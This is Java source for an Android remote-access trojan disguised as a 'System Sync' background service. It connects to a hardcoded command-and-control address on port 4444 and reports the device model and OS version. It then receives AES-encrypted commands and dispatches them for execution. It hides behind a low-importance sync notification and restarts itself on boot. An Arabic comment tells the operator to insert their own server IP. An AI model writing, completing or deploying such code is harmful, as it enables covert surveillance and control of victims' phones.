package com.system.sync;

import android.app.*;
import android.content.*;
import android.os.*;
import java.io.*;
import java.net.*;
import java.security.MessageDigest;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.security.SecureRandom;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class SyncService extends Service {
    @Override public android.os.IBinder onBind(android.content.Intent intent) { return null; }
    public static final String C2_IP = "100.76.209.213"; // غيّر ده لـ IP سيرفرك
    public static final int C2_PORT = 4444;
    public static final String PSK = "NyxPremium2024SuperSecretKey";
    private boolean running = true;
    private Socket socket;
    private DataInputStream in;
    private DataOutputStream out;
    private SecretKeySpec key;
    private CommandHandler handler;
    private ExecutorService pool = Executors.newCachedThreadPool();

    @Override
    public void onCreate() {
        super.onCreate();
        handler = new CommandHandler(this);
        try {
            byte[] k = MessageDigest.getInstance("SHA-256").digest(PSK.getBytes());
            key = new SecretKeySpec(k, "AES");
        } catch (Exception ignored) {}
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        NotificationChannel ch = new NotificationChannel("sys_sync", "System Sync", NotificationManager.IMPORTANCE_MIN);
        getSystemService(NotificationManager.class).createNotificationChannel(ch);
        startForeground(1, new Notification.Builder(this, "sys_sync")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setContentTitle("System syncing...")
                .build());

        new Thread(() -> {
            while (running) {
                try {
                    socket = new Socket(C2_IP, C2_PORT);
                    in = new DataInputStream(new BufferedInputStream(socket.getInputStream()));
                    out = new DataOutputStream(new BufferedOutputStream(socket.getOutputStream()));
                    
                    // إرسال بيانات الترحيب
                    sendData("HELLO|" + Build.MODEL + "|" + Build.VERSION.RELEASE);
                    
                    while (running) {
                        String cmd = receiveData();
                        if (cmd != null) {
                            final String c = cmd;
                            pool.execute(() -> handler.dispatch(c));
                        }
                    }
                } catch (Exception e) {
                    try { Thread.sleep(5000); } catch (Exception ignored) {}
                }
            }
        }).start();

        return START_STICKY;
    }

    public synchronized void sendData(String msg) {
        try {
            byte[] nonce = new byte[12];
            new SecureRandom().nextBytes(nonce);
            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(Cipher.ENCRYPT_MODE, key, new GCMParameterSpec(128, nonce));
            byte[] enc = c.doFinal(msg.getBytes("UTF-8"));
            out.writeInt(12 + enc.length);
            out.write(nonce);
            out.write(enc);
            out.flush();
        } catch (Exception ignored) {}
    }

    private String receiveData() {
        try {
            int len = in.readInt();
            byte[] buf = new byte[len];
            in.readFully(buf);
            byte[] nonce = new byte[12];
            System.arraycopy(buf, 0, nonce, 0, 12);
            byte[] enc = new byte[len - 12];
            System.arraycopy(buf, 12, enc, 0, enc.length);
            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(Cipher.DECRYPT_MODE, key, new GCMParameterSpec(128, nonce));
            return new String(c.doFinal(enc), "UTF-8");
        } catch (Exception e) { return null; }
    }

    public static class BootReceiver extends BroadcastReceiver {
        @Override public void onReceive(Context context, Intent intent) {
            if (Intent.ACTION_BOOT_COMPLETED.equals(intent.getAction()) || 
                "android.intent.action.QUICKBOOT_POWERON".equals(intent.getAction())) {
                Intent i = new Intent(context, SyncService.class);
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(i);
                else context.startService(i);
            }
        }
    }
}